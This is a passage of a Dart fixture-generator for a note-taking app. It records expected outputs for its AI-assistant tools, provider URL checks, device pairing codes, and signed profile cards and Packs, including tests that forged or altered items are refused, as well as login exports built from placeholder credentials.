        'See [Passport](oldbrainfix://note/${passport.id}), '
        '**[bank](OLDBRAINFIX://note/${bank.id})**, '
        '[[x](oldbrainfix://note/note:c)](oldbrainfix://note/${secret.id}), '
        '`[code](oldbrainfix://note/note:d)`, [Home](oldbrainfix://area/${home.id}) '
        'and [Start new](oldbrainfix://guide/getting-started#start-new).';
    _write(
      File('${out.path}/ask_tools.json'),
      '${_json.convert({
        'now': _iso(now),
        'system': askSystem,
        'tools': askTools(),
        'searchFirst': searchFirst('Wo ist mein Pass? 🛂'),
        'readFirst': readFirst([passport.id, wifi.id, lease.id, physio.id]),
        'answerNow': answerNow('Where is my "passport"?'),
        'answerAgain': answerAgain('Wie kannst du mir helfen?'),
        'askNow': askNow(now, _europe),
        'checked': [
          for (final read in [
            <String>[],
            [passport.id],
            [passport.id, bank.id, secret.id],
          ]) () {
              final (text, unchecked) = checkedAnswer(links, read);
              return {'text': links, 'read': read, 'checked': text, 'unchecked': unchecked, 'linked': linkedNotes(text)};
            }(),
        ],
        'urls': {
          for (final url in ['https://api.deepseek.com', 'http://localhost:11434/v1', 'http://127.0.0.1:1234/v1', 'http://[::1]:8080/v1', 'http://[fe80::1%25eth0]/v1', 'http://[fd00::5]/v1', 'http://[::ffff:192.168.1.2]/v1', 'http://192.168.1.20:11434/v1', 'http://172.31.0.1/v1', 'http://172.32.0.1/v1', 'http://169.254.1.1/v1', 'http://010.0.0.5/v1', 'http://10.0.0.5/v1', 'http://nas.local:11434/v1', 'HTTP://LOCALHOST/v1', 'http://user:pw@localhost/v1', 'http://api.example.com/v1', 'http://8.8.8.8/v1', 'ftp://localhost/v1', 'localhost:11434', 'https://', '']) url: askUrlAllowed(url),
        },
        // Listing the provider's models (obf-1249): the requests, the
        // replies read to the ids or the kind of failure, and what is
        // offered once the user removed some.
        'models': {
          'requests': [
            for (final provider in [const AskProvider(protocol: AskProtocol.anthropic, url: anthropicUrl, model: '', key: ' sk-ant-test '), const AskProvider(protocol: AskProtocol.openai, url: ' https://openrouter.ai/api/v1/ ', model: 'deepseek-chat', key: 'sk-or-test'), const AskProvider(protocol: AskProtocol.openai, url: 'http://localhost:11434/v1//', model: '', key: ' ')]) () {
                final request = askModelsRequest(provider);
                return {
                  'protocol': provider.protocol.name,
                  'url': provider.url,
                  'key': provider.key,
                  'request': {
                    'url': request.url,
                    'headers': [
                      for (final (name, value) in request.headers) [name, value],
                    ],
                    'body': request.body,
                  },
                };
              }(),
          ],
          'replies': [
            for (final (status, body) in [(200, '{"data":[{"type":"model","id":"claude-opus-5-5","display_name":"Claude Opus 5.5","created_at":"2026-11-01T00:00:00Z"},{"type":"model","id":" claude-sonnet-5\\t","display_name":"Claude Sonnet 5","created_at":"2026-10-01T00:00:00Z"},{"type":"model","id":"claude-opus-5-5","display_name":"Claude Opus 5.5"},{"type":"model","id":"","display_name":"Nameless"}],"has_more":false,"first_id":"claude-opus-5-5","last_id":"claude-sonnet-5"}'), (200, '{"object":"list","data":[{"id":"qwen3:4b","object":"model","created":1765000000,"owned_by":"library"},{"id":"\\u00a0llama3.2:latest\\u2003","object":"model"},{"id":"qwen3:4b","object":"model"},{"id":"   ","object":"model"},{"id":7,"object":"model"},{"object":"model"},"gemma3"]}'), (200, '{"data":[]}'), (401, '{"type":"error","error":{"type":"authentication_error","message":"invalid x-api-key"}}'), (403, '{"error":"forbidden"}'), (500, '{"error":{"message":"overloaded","type":"server_error"}}'), (404, '<html>404 page not found</html>'), (200, '<html>models</html>'), (200, '{"models":["qwen3:4b"]}'), (200, '[]')]) () {
                try {
                  return {'status': status, 'body': body, 'models': askModelsOf(ProviderReply(status, body))};
                } on AskError catch (e) {
                  return {'status': status, 'body': body, 'error': e.failure.name, if (e.failure != AskFailure.unreadable) 'message': e.message};
                }
              }(),
          ],
          'offered': [
            for (final (listed, removed) in [
              (['claude-opus-5-5', 'claude-sonnet-5', 'claude-haiku-5'], <String>[]),
              (['claude-opus-5-5', 'claude-sonnet-5', 'claude-haiku-5'], ['claude-sonnet-5', 'gone-model']),
              (['qwen3:4b', 'llama3.2:latest'], ['qwen3:4b', 'llama3.2:latest']),
              (<String>[], ['qwen3:4b']),
            ]) {'listed': listed, 'removed': removed, 'offered': offeredAskModels(listed, removed)},
          ],
        },
        'calls': [
          for (final (name, args) in calls) () {
              final output = store.askTool(name, args, _europe);
              return {'name': name, 'args': args, 'output': output.text, 'isError': output.isError};
            }(),
        ],
        // The user guide in the language of the app (obf-1223).
        'guide': [
          for (final (language, args) in [
            ('en', <String, Object?>{}),
            ('de', <String, Object?>{}),
            ('en', {'page': 'calendar-apps'}),
            ('de', {'page': 'calendar-apps'}),
            ('en', {'page': 'calendar-apps', 'box': 'see-your-family-calendar-on-the-agenda'}),
            ('de', {'page': 'getting-started', 'box': 'neu-anfangen'}),
            ('fr', {'page': 'calendar-apps'}),
            ('en', {'page': 'nope'}),
            ('en', {'page': 'calendar-apps', 'box': 'nope'}),
            ('en', {'page': 7, 'box': 'start-new'}),
          ]) () {
              final output = store.askTool('read_guide', args, _europe, language: language);
              return {'language': language, 'args': args, 'output': output.text, 'isError': output.isError};
            }(),
        ],
        // A box's section of the compendium, long ones cut (obf-1336).
        'compendium': [
          for (final (language, args) in [
            ('en', {'page': 'getting-started', 'box': 'start-new'}),
            ('de', {'page': 'getting-started', 'box': 'neu-anfangen'}),
            ('en', {'page': 'capture-and-sort', 'box': 'the-note-editor'}),
            ('de', {'page': 'capture-and-sort', 'box': 'der-notiz-editor'}),
            ('fr', {'page': 'formatted-text-transcripts-photo-texts', 'box': 'format-a-notes-text'}),
            ('en', {'page': 'nope', 'box': 'start-new'}),
            ('en', {'page': 'calendar-apps', 'box': 'nope'}),
            ('en', <String, Object?>{}),
            ('en', {'page': 'getting-started'}),
            ('en', {'page': 7, 'box': 'start-new'}),
          ]) () {
              final output = store.askTool('read_compendium', args, _europe, language: language);
              return {'language': language, 'args': args, 'output': output.text, 'isError': output.isError};
            }(),
        ],
      })}\n',
    );
  } finally {
    store.close();
  }
}

String _iso(DateTime at) => at.toUtc().toIso8601String();

/// Pair codes the desktop must write and read the same, and addresses
/// typed by hand for a paired Device (#267).
Map<String, Object?> _pairCodes() {
  final fp = [for (var i = 0; i < 32; i++) (i * 7 + 3) & 0xff];
  final codes = [
    for (final (host, port, pin) in [
      ('192.168.1.23', 45231, '042817'),
      ('10.0.0.5', 8080, '999999'),
      ('172.16.4.200', 1, '000000'),
    ])
      {
        'host': host,
        'port': port,
        'pin': pin,
        'fingerprint': hex(fp),
        'full': encodePairCode(host, port, pin, fp),
        'typed': encodePairCode(host, port, pin, fp, typed: true),
      },
  ];
  // Version 1 says none (ADR 0034): a later one starts with its version.
  final typed = (codes[1]['typed'] as String).replaceAll('_', '');
  final full = (codes[0]['full'] as String).replaceAll('_', '');
  return {
    'codes': codes,
    'typedAs': {
      'R2M02 5XGNW 0AEG8 3188H G7S65 MTO': 'r2m02_5xgnw_0aeg8_3188h_g7s65_mt0',
    },
    'invalid': [
      'nope',
      '',
      'r2m02_5xgnw_0aeg8',
      // Cut short, or one too many, a code of 10.x starts with 1.
      typed.substring(0, typed.length - 1),
      '1$typed',
      // Too short for any code, or not base32.
      '2abcd',
      '2${'!' * 30}',
      // A length version 1 has: read as version 1, port 0.
      '2${'0' * 27}',
    ],
    'newer': ['2$typed', '9 ${typed.toUpperCase()} 00', '3${full}x'],
    // Addresses typed by hand for a paired Device (#267), read or refused.
    'addresses': [
      for (final typed in [
        'Desk.Tail1234.ts.net',
        ' 100.101.102.103:4711 ',
        '[FD7A:115C::1]:80',
        'fd7a::1',
        'https://desk.local:4711/x?y',
        'HTTP://192.168.1.5',
        'desk.',
        '',
        'desk:0',
        'desk:+80',
        'desk:0x50',
        'desk:65536',
        'desk:080',
        'a b',
        'ftp://desk',
        '[desk]:1',
        '[fd7a::1]x',
        'me@desk',
        'desk:',
        'des\u212A',
        'dësk',
      ])
        {
          'typed': typed,
          'host': HandAddress.parse(typed)?.host,
          'port': HandAddress.parse(typed)?.port,
          'text': HandAddress.parse(typed)?.text,
        },
    ],
  };
}

/// Files and values of a later version (ADR 0034) and what each core
/// makes of them: Sent Items, Backup headers, the opened keys and
/// Profiles files of the shared folder, local settings. Backup headers
/// are read from files in [work]; [header] is a whole one.
Map<String, Object?> _laterFormats(Directory work, String header) {
  final store = _store();
  try {
    String opens(String file) {
      try {
        openSentItem(store, utf8.encode(file));
        return 'opened';
      } on SentItemNeedsUpdate {
        return 'needsUpdate';
      } on NotASentItem {
        return 'notASentItem';
      } on SentItemNotForUs {
        return 'notForUs';
      }
    }

    var n = 0;
    String reads(String line) {
      final file = File('${work.path}/later${n++}.$backupExtension')
        ..writeAsStringSync('$line\n');
      try {
        return readBackupHeader(file.path) == null ? 'none' : 'header';
      } on BackupException catch (e) {
        return e.problem.name;
      }
    }

    String withFormat(String format) =>
        '{"format":$format,${header.substring(1)}';
    const objects = [
      '{"v":2,"signing":[]}',
      '{"v":"1"}',
      '{"v":1.0}',
      '{"v":null}',
      '{"v":0}',
      '{"v":1,"signing":[]}',
      '{"signing":[]}',
      '{"a":{"v":2}}',
      'not json',
      '"v"',
      '[{"v":2}]',
      '[1,{"v":1}]',
      '[[{"v":2}]]',
    ];
    return {
      'sentItems': {
        for (final file in [
          '{"format":3,"item":"x","sig":"y"}',
          '{"format":"2","item":"x","sig":"y"}',
          '{"format":2.0,"item":"x","sig":"y"}',
          '{"format":1e0,"item":"x","sig":"y"}',
          '{"format":null}',
          '{"format":0}',
          '{"format":3,"sealed":"AAAA","to":[]}',
          '{"format":1,"item":"x","sig":"y"}',
          '{"format":2,"item":"x","sig":"y"}',
          '{"item":"x","sig":"y"}',
          '{"sealed":"AAAA","to":[]}',
          '{}',
          '[]',
        ])
          file: opens(file),
      },
      'backupHeaders': {
        for (final line in [
          header,
          withFormat('1'),
          withFormat('2'),
          withFormat('"1"'),
          withFormat('1.0'),
          withFormat('null'),
          '{"format":2,"type":"$backupType"}',
          '{"format":2,"type":"other"}',
          '{"format":1,"type":"$backupType"}',
          'not json',
        ])
          line: reads(line),
      },
      'folderFiles': {
        for (final plain in objects) plain: laterFolderFile(utf8.encode(plain)),
      },
      'settings': {for (final value in objects) value: laterSetting(value)},
    };
  } finally {
    store.close();
  }
}

/// The writer's key record, as it travels.
Map<String, Object?> _keys() {
  final key = SigningKey.fromSeed(_seed);
  final record = KeyRecord.make(key);
  final other = KeyRecord.make(SigningKey.fromSeed(_joinerSeed));
  return {
    'record': record.toJson(),
    // Another key claiming the writer's device: not valid.
    'claimed': KeyRecord(
      record.device,
      other.publicKey,
      other.signature,
    ).toJson(),
  };
}

/// Profiles (ADR 0017): names as typed and as kept, initials, colours,
/// short codes, records and their bytes, the own Profile as this Device
/// keeps it, and a picture made here for the desktop to take in.
/// The `person:` settings of [store], the picture made again only noted,
/// since the two cores' JPEG encoders write other bytes.
Map<String, Object?> _cardPeople(Store store) => {
  for (final (key, value) in store.localSettingsWithPrefix('person:'))
    key: {
      for (final MapEntry(:key, :value)
          in (jsonDecode(value) as Map<String, Object?>).entries)
        key: key == 'shown' ? true : value,
    },
};

/// Profile cards (#107): Ada (the writer's key) with a picture makes her
/// card and the one answering another; Ben (the joiner's key) opens
/// cards in turn, each changed, signed by a key not bound, wrapped in
/// text, scanned in person, copied under another first key, his own, and
/// hers after he blocked her; between them he takes her Profile with
/// its picture at the same version, which replaces the card's record.
void _cardsFixture(Directory root) {
  final dir = Directory('${root.path}/cards');
  DateTime clock() => DateTime.utc(2026, 3, 1, 9);
  var ids = 0;
  Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
  final ada = Store.inMemory(
    clock: clock,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  final ben = Store.inMemory(
    clock: clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  );
  final eve = SigningKey.fromSeed(
    Uint8List.fromList(List<int>.generate(32, (i) => 97 + i)),
  );
  try {
    ada
      ..applyProfileDefaults(name: 'Ada')
      ..setOwnProfilePicture(
        makeProfilePicture(_gradient(320, 240), left: 40, top: 0, size: 240),
      );
    ben.applyProfileDefaults(name: 'Ben');
    Map<String, String> settings(Store store) => {
      for (final (key, value) in store.localSettingsWithPrefix('profile'))
        key: value,
    };
    final makerSettings = settings(ada);
    final receiverSettings = settings(ben);
    final card = ada.profileCard()!;
    final back = ada.profileCard(back: true)!;
    final answer = ben.profileCard(back: true)!;
    final adaId = ada.ownProfile!.id;

    String b64(List<int> bytes) => base64Url.encode(bytes).replaceAll('=', '');
    String signed(SigningKey key, String payload) =>
        '$profileCardLink${b64(utf8.encode(payload))}.'
        '${b64(base64.decode(key.sign(profileCardBytes(payload))))}';
    final hash = card.indexOf('#');
    final parts = card.substring(hash + 1).split('.');
    final payload = utf8.decode(
      base64Url.decode(base64Url.normalize(parts[0])),
    );
    final json = jsonDecode(payload) as Map<String, Object?>;
    final flagged = jsonEncode({'back': true, ...json});
    final eveRecord = KeyRecord.make(eve).toJson();
    final unbound = signed(eve, jsonEncode({...json, 'key': eveRecord}));
    final copiedRecord = jsonEncode({'id': adaId, 'name': 'Ada', 'version': 9});
    final copied = signed(
      eve,
      jsonEncode({
        'format': 1,
        'key': eveRecord,
        'profile': SignedProfile(
          record: copiedRecord,
          signer: eve.publicBase64,
          sig: eve.sign(profileRecordBytes(copiedRecord)),
          first: eve.publicBase64,
        ).toJson(),
      }),
    );
    final wrapped = StringBuffer('Here is my card:\n');
    for (var i = 0; i < card.length; i += 64) {
      wrapped.writeln(card.substring(i, (i + 64).clamp(0, card.length)));
    }

    final steps = <Map<String, Object?>>[];
    void step(String what, Map<String, Object?> op, Store store, Object? out) =>
        steps.add({
          'case': what,
          ...op,
          'out': out,
          'people': _cardPeople(store),
          'keys': {
            for (final (key, value) in store.localSettingsWithPrefix('key:'))
              key: value,
          },
        });
    Map<String, Object?> opened(CardOpened o) => {
      'taken': o.taken.name,
      'id': o.id,
      'offerBack': o.offerBack,
    };
    void open(String what, Store store, String text, {bool inPerson = false}) =>
        step(
          what,
          {
            'store': store == ada ? 'maker' : 'receiver',
            'open': text,
            'inPerson': inPerson,
          },
          store,
          opened(store.openProfileCard(text, inPerson: inPerson)),
        );
    open(
      'changed after it was signed',
      ben,
      '$profileCardLink${b64(utf8.encode(flagged))}.${parts[1]}',
    );
    open('signed by a key not bound', ben, unbound);
    open('through a messenger', ben, card);
    open('wrapped in text', ben, '$wrapped\u200B(see you).');
    open(
      'the card alone, scanned in person',
      ben,
      ' ${parts.join('.')} ',
      inPerson: true,
    );
    open('a copied id', ben, copied, inPerson: true);
    final full = ada.ownProfileForOthers;
    step(
      'her Profile with the picture',
      {'store': 'receiver', 'take': full},
      ben,
      ben.takePerson(full).name,
    );
    open('the card after it', ben, back);
    open('his own', ben, answer);
    open('his answer', ada, answer);
    ben.blockPerson(adaId);
    step('blocked', {'store': 'receiver', 'block': adaId}, ben, null);
    open('a blocked person\'s', ben, card);

    _write(
      File('${dir.path}/cards.json'),
      '${_json.convert({'maker': makerSettings, 'receiver': receiverSettings, 'card': card, 'back': back, 'answer': answer, 'steps': steps})}\n',
    );
  } finally {
    ada.close();
    ben.close();
  }
}

/// Packs (#164, ADR 0043): Ada makes a Pack of her Health as the tree
/// starts and with everything and her Profile; Ben, who has a Health of
/// his own, opens and adds each, claimed and not, and refuses a changed
/// one, one of a later format and hers after he blocked her.
void _packFixture(Directory root) {
  final out = Directory('${root.path}/pack')..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  DateTime wall(DateTime utc) => utc;
  try {
    final places = Places(ada);
    final notes = Notes(ada);
    final health = places.addArea('Health');
    final running = places.addTopic(health.id, 'Running');
    final garden = places.addArea('Garden');
    final water = notes.capture(
      '# Water\nDrink **two** ☐ glasses ☐',
      format: TextFormats.markdown,
      place: health.id,
    );
    notes.amend(water.id, 'And one more in the evening');
    final boxes = notes.byId(water.id)!.boxes;
    Boxes(ada).tick(water.id, boxes.first.id, BoxState.done);
    Routines(ada).spawn(
      water.id,
      Schedule(
        start: Day(2025, 12, 1),
        times: [ClockTime(8, 0)],
        rule: Recurrence.parse('FREQ=DAILY;COUNT=3'),
      ),
    );
    Routines(ada).spawn(
      water.id,
      Schedule(start: Day(2026, 1, 20), times: [ClockTime(9, 30)]),
    );
    Routines(ada).spawn(
      water.id,
      Schedule(start: Day(2025, 12, 24), times: [ClockTime(18, 0)]),
    );
    // A rule that takes its day from its start: the copy keeps 14
    // February (obf-1396).
    Routines(ada).spawn(
      water.id,
      Schedule(
        start: Day(2025, 2, 14),
        times: [ClockTime(7, 30)],
        rule: Recurrence.parse('FREQ=YEARLY'),
      ),
    );
    final bag = notes.capture('Bag\nShoes\nBottle', place: running.id);
    Checklists(ada).make(bag.id);
    Checklists(ada).check(Checklists(ada).byNote(bag.id)!.lines.first.id);
    final shop = notes.capture('Shop\nGel\nSocks', place: running.id);
    ShoppingLists(ada).make(shop.id);
    final gel = ShoppingLists(ada).byNote(shop.id, wall)!.lines.first;
    ShoppingLists(ada)
        .setReappear(gel.id, Reappear.after(2, ReappearUnit.week));
    ShoppingLists(ada).check(gel.id, wall);
    final laps = notes.capture('Laps\nAround the park', place: running.id);
    final tallies = Tallies(ada);
    final count = tallies.addField(laps.id, name: 'Laps', target: 10);
    final rounds = tallies.addField(laps.id, name: 'Rounds');
    // As #200 wrote a multiplier.
    ada.append(laps.id, TallyKeys.field(rounds, TallyKeys.multiplies), count);
    tallies.add(laps.id, values: {count: 4, rounds: 2}, line: 'Windy');
    final digging = notes.capture('Digging', place: garden.id);
    tallies.addField(digging.id, name: 'Minutes', unit: 'min');
    tallies.addField(digging.id, name: 'Watered', check: true);
    tallies.setBar(digging.id, TallyPeriod.month);
    tallies.setSets(digging.id, 3);
    tallies.add(digging.id, values: {}, line: 'Beds');
    final training = notes.capture('Training', place: running.id);
    Sessions(ada).spawn(
      training.id,
      Schedule(
        start: Day(2025, 12, 1),
        times: [ClockTime(7, 0)],
        rule: Recurrence.parse('FREQ=WEEKLY;BYDAY=MO,WE'),
      ),
      pool: [laps.id, digging.id],
      count: 1,
      rule: SessionRule.least,
    );
    Sessions(ada).setCountOn(training.id, 3, 2);
    final route = notes.capture(
      'Route',
      place: running.id,
      photos: [_photo(41)],
      recordings: [_recording(42)],
    );
    final media = notes.byId(route.id)!;
    // Texts beside the files, as versions before obf-1234 kept them.
    ada
      ..append(route.id, NoteKeys.ocr(media.photos.single), 'Park map')
      ..append(
        route.id,
        NoteKeys.transcript(media.recordings.single),
        'Turn left',
      );
    final frog = notes.capture('Fix the bike', place: health.id);
    Frogs(ada).spawn(frog.id);
    final eaten = notes.capture('Buy shoes', place: health.id);
    Frogs(ada).markDone(Frogs(ada).spawn(eaten.id).id);
    _write(File('${out.path}/sender.jsonl'), _log(ada));
    _writeBlobs(ada, out);
    ada.applyProfileDefaults(name: 'Ada');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert([
        for (final (key, value) in ada.localSettingsWithPrefix('profile')) [key, value],
      ])}\n',
    );
    Places(ben).addArea('Health');
    _write(File('${out.path}/receiver.jsonl'), _log(ben));

    final made = DateTime.utc(2026, 1, 10, 12);
    _held = made;
    final pack = ada.packOf(health.id);
    Object? item(PackItem i) => {
      'key': i.key,
      'kind': i.kind.name,
      'note': i.note,
      'index': i.index,
      'size': i.size,
      'children': [for (final c in i.children) item(c)],
    };
    List<String> sorted(Set<String> keys) => keys.toList()..sort();
    Map<String, Object?> treeOf(Pack p) {
      final start = p.exportTicks();
      var off = p.allKeys();
      final session = p.notes.indexWhere((n) => n.session != null);
      for (final t in p.notes[session].session!.pool) {
        off = p.tick(off, PackItemKeys.note(t), false);
      }
      return {
        'items': [for (final i in p.tree()) item(i)],
        'start': sorted(start),
        'startSize': p.size(start),
        'all': sorted(p.allKeys()),
        'allSize': p.size(p.allKeys()),
        'untickedPool': sorted(off),
        'untickedPoolSize': p.size(off),
      };
    }

    // The Pack of everything Feedback offers (#214), and without Garden.
    final everything = ada.packOfAll();
    final withoutGarden = ada.packOfAll(closed: {garden.id});
    final route0 = pack.notes.indexWhere((n) => n.text == 'Route');
    final first = {
      ...pack.exportTicks(),
      PackItemKeys.photo(route0, 0),
      PackItemKeys.recording(route0, 0),
    };
    final plain = ada.writePack(pack, first);
    final signed = ada.writePack(pack, pack.allKeys(), addProfile: true);
    File('${out.path}/pack.$packExtension').writeAsBytesSync(plain);
    File('${out.path}/signed.$packExtension').writeAsBytesSync(signed);

    final added = DateTime.utc(2026, 1, 11, 18);
    _held = added;
    var ids = 0x1100;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final openedPlain = ben.openPack(plain);
    var mark = ben.currentSeq();
    final addedPlain = ben.addPack(
      openedPlain,
      openedPlain.pack.allKeys(),
      claim: true,
      wallClock: wall,
      suffix: 'Pack',
      noArea: 'From a Pack',
    );
    _writeAfter(ben, mark, File('${out.path}/added.jsonl'));
    ids = 0x1200;
    final openedSigned = ben.openPack(signed);
    mark = ben.currentSeq();
    final addedSigned = ben.addPack(
      openedSigned,
      openedSigned.pack.allKeys(),
      claim: false,
      wallClock: wall,
      suffix: 'Pack',
      noArea: 'From a Pack',
    );
    _writeAfter(ben, mark, File('${out.path}/badged.jsonl'));
    Map<String, Object?> badgesOf() => {
      for (final n in Notes(ben).all())
        if (ben.packFrom(n.id) case final from?)
          n.id: {'id': from.id, 'name': from.name},
    };
    final badges = badgesOf();
    // As a modified app in a Shared Area would (Q554 (a)): another
    // person's Device writes `packFrom` on a badged Note and on one
    // without a badge, an hour later; neither counts.
    final cy = Store.inMemory(
      clock: _clock,
      newKey: () => SigningKey.fromSeed(_restoredSeed),
    )..setLocalSetting('author', 'Cy');
    final forged = jsonEncode({'id': 'cy', 'name': 'Cy'});
    final foreignMark = cy.currentSeq();
    final noteIds = Notes(ben).all().map((n) => n.id);
    for (final note in [
      badges.keys.first,
      noteIds.firstWhere((id) => !badges.containsKey(id)),
    ]) {
      cy.append(
        note,
        PackKeys.from,
        forged,
        date: added.add(const Duration(hours: 1)),
      );
    }
    _writeAfter(cy, foreignMark, File('${out.path}/foreign.jsonl'));
    for (final e in cy.entriesAfter(foreignMark)) {
      ben.insert(e);
    }
    cy.close();
    final foreignBadges = badgesOf();

    final changed = utf8.encode(
      utf8.decode(signed).replaceFirst('Shoes', 'Boots'),
    );
    File('${out.path}/changed.$packExtension').writeAsBytesSync(changed);
    final json = jsonDecode(utf8.decode(plain)) as Map<String, Object?>;
    final later = utf8.encode(jsonEncode({'format': 2, ...json}));
    File('${out.path}/later.$packExtension').writeAsBytesSync(later);
    String refusal(List<int> bytes) {
      try {
        ben.openPack(bytes);
        return 'opened';
      } on Exception catch (e) {
        return '$e';
      }
    }

    final refusedChanged = refusal(changed);
    final refusedLater = refusal(later);
    ben.openProfileCard(ada.profileCard()!);
    ben.blockPerson(ada.ownProfile!.id);
    final refusedBlocked = refusal(signed);
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'times': {'made': made.toIso8601String(), 'added': added.toIso8601String()},
        'tree': treeOf(pack),
        'everything': treeOf(everything),
        'everythingTexts': [for (final n in everything.notes) n.text],
        'everythingAreas': [for (final a in everything.areas) a.name],
        'withoutGarden': treeOf(withoutGarden),
        'withoutGardenTexts': [for (final n in withoutGarden.notes) n.text],
        'openedTree': treeOf(openedPlain.pack),
        'openedSignedTree': treeOf(openedSigned.pack),
        'from': {'id': openedSigned.from?.id, 'name': openedSigned.from?.name, 'kept': openedSigned.fromKept},
        'addedPlain': {'areas': addedPlain.areas, 'notes': addedPlain.notes},
        'addedSigned': {'areas': addedSigned.areas, 'notes': addedSigned.notes},
        'areaNames': {for (final a in Places(ben).areas()) a.id: a.name},
        'badges': badges,
        'foreignBadges': foreignBadges,
        'refused': {'changed': refusedChanged, 'later': refusedLater, 'blocked': refusedBlocked},
      })}\n',
    );
  } finally {
    _held = null;
    ada.close();
    ben.close();
  }
}

/// Logins going out (obf-1200, ADR 0064): Ada's Area Passwords with a
/// plain Login holding a password and a one-time code, a formatted one
/// with a covered password and a username that is a mark, and a Plain
/// Note. Each export without and with the secrets: the export text, what
/// Copy text and Share hand along and the AXT record; the Pack of the
/// Area, Ben adding both; Sent Items of the plain Login, first without,
/// then with the secrets as an update, and of the formatted one with
/// them, Ben accepting each; and the Logins Ben holds then.
void _loginExportsFixture(Directory root) {
  final out = Directory('${root.path}/login-exports')
    ..createSync(recursive: true);
  final ada = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ben');
  DateTime wall(DateTime utc) => utc;
  try {
    final notes = Notes(ada);
    final area = Places(ada).addArea('Passwords');
    final bank = notes.capture(
      'Bank\nuser: emil\npass: geheim\nhttps://bank.example\n'
      'otpauth://totp/Bank?secret=JBSWY3DP\nGiro',
      place: area.id,
    );
    Logins(ada).make(bank.id);
    final shop = notes.capture(
      '# Shop\n**pass:** ||a\\*b||\nuser: em|il\nurl: shop.example',
      format: TextFormats.markdown,
      place: area.id,
    );
    Logins(ada).make(shop.id);
    final milk = notes.capture('Milk', place: area.id);
    _write(File('${out.path}/sender.jsonl'), _log(ada));
    // Her Profile, which every Sent Item carries.
    ada.applyProfileDefaults(name: 'Ada');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert([
        for (final (key, value) in ada.localSettingsWithPrefix('profile')) [key, value],
      ])}\n',
    );
    final made = DateTime.utc(2026, 1, 10, 12);
    _held = made;
    final ids = [bank.id, shop.id, milk.id];
    final logins = Logins(ada);
    Map<String, Object?> both(Object? Function(bool secrets) of) => {
      'without': of(false),
      'with': of(true),
    };
    final texts = {
      for (final id in ids)
        id: both((secrets) => logins.exportText(id, secrets: secrets)),
    };
    final shares = {
      for (final id in ids)
        if (notes.byId(id) case final note?)
          id: both(
            (secrets) => _share(
              NoteShare.of(
                note,
                notes.sections(id),
                date: (captured) => captured.toUtc().toIso8601String(),
                text: logins.exportText(id, secrets: secrets),
              ),
            ),
          ),
    };
    final records = {
      for (final id in ids)
        id: both((secrets) {
          final record = AxtFiles(ada).axtRecordOf(id, secrets: secrets);
          return record == null
              ? null
              : {'type': record.$1, 'value': record.$2};
        }),
    };
    final packs = {
      for (final secrets in [false, true])
        secrets: ada.packOf(area.id, secrets: secrets),
    };
    for (final MapEntry(key: secrets, value: pack) in packs.entries) {
      File('${out.path}/${secrets ? 'with' : 'without'}.$packExtension')
          .writeAsBytesSync(ada.writePack(pack, pack.exportTicks()));
    }

    // Sent Items, signed only: the plain Login without its secrets, then
    // with them as an update, and the formatted one with them.
    var counted = 0x500;
    Store.idMaker = () => (++counted).toRadixString(16).padLeft(32, '0');
    var mark = ada.currentSeq();
    final sent = [(bank.id, false), (bank.id, true), (shop.id, true)];
    final files = [
      for (final (i, (id, secrets)) in sent.indexed)
        (
          '$i-${secrets ? 'with' : 'without'}',
          encodeSentItem(sentItemOf(ada, id, secrets: secrets), ada.signingKey),
        ),
    ];
    _writeAfter(ada, mark, File('${out.path}/sent.jsonl'));
    for (final (name, bytes) in files) {
      File('${out.path}/$name.$sentItemExtension').writeAsBytesSync(bytes);
    }

    // Ben accepts each Sent Item in turn, then adds both Packs.
    final added = DateTime.utc(2026, 1, 11, 18);
    _held = added;
    counted = 0x600;
    mark = ben.currentSeq();
    final accepted = [
      for (final (_, bytes) in files)
        acceptSentItem(ben, openSentItem(ben, bytes).item),
    ];
    _writeAfter(ben, mark, File('${out.path}/accepted.jsonl'));
    counted = 0x700;
    mark = ben.currentSeq();
    for (final secrets in [false, true]) {
      final opened = ben.openPack(
        File('${out.path}/${secrets ? 'with' : 'without'}.$packExtension')
            .readAsBytesSync(),
      );
      ben.addPack(
        opened,
        opened.pack.allKeys(),
        claim: true,
        wallClock: wall,
        suffix: 'Pack',
        noArea: 'From a Pack',
      );
    }
    _writeAfter(ben, mark, File('${out.path}/added.jsonl'));
    final held = Logins(ben);
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'times': {'made': made.toIso8601String(), 'added': added.toIso8601String()},
        'notes': ids,
        'holds': logins.holdsLogins([...ids, bank.id]),
        'texts': texts,
        'shares': shares,
        'records': records,
        'packLogins': {for (final MapEntry(:key, :value) in packs.entries) (key ? 'with' : 'without'): value.logins},
        'accepted': accepted,
        'logins': {
          for (final n in Notes(ben).all())
            if (held.byNote(n.id) case final login?) n.id: {'text': n.text, 'username': login.username, 'password': login.password, 'addresses': login.addresses, 'oneTimeCode': login.oneTimeCode},
        },
      })}\n',
    );
  } finally {
    _held = null;
    ada.close();
    ben.close();
  }
}

/// Taking Notes back from a Backup (#285): Ada's Device with her Work
/// before her Health, a Routine and a Reminder, a Checklist, a Tally a
/// Session picks, a photo and a recording longer than a chunk with their
/// texts, an open Frog, a Note in the trash and one filed nowhere, and in
/// her Work her own card Account and one not Mine with their Transactions
/// (obf-1383) and the Person who holds the second (obf-1382), backed up
/// with counted random bytes; a day later she has removed the photo and
/// the recording, opens the Backup and adds some of its Notes back, the
/// two Accounts and the Person as they were. Nothing of the Backup's
/// identity is drawn: the fixtures after this one keep their ids.
Future<void> _backupNotesFixture(Directory root) async {
  final out = Directory('${root.path}/backup-notes')
    ..createSync(recursive: true);
  final keep = secretBytes;
  secretBytes = _counted(700);
  final ada = _store();
  final work = Directory.systemTemp.createTempSync('oldbrainfix_notes_');
  DateTime wall(DateTime utc) => utc;
  try {
    final places = Places(ada);
    final notes = Notes(ada);
    final health = places.addArea('Health');
    final running = places.addTopic(health.id, 'Running');
    final office = places.addArea('Work');
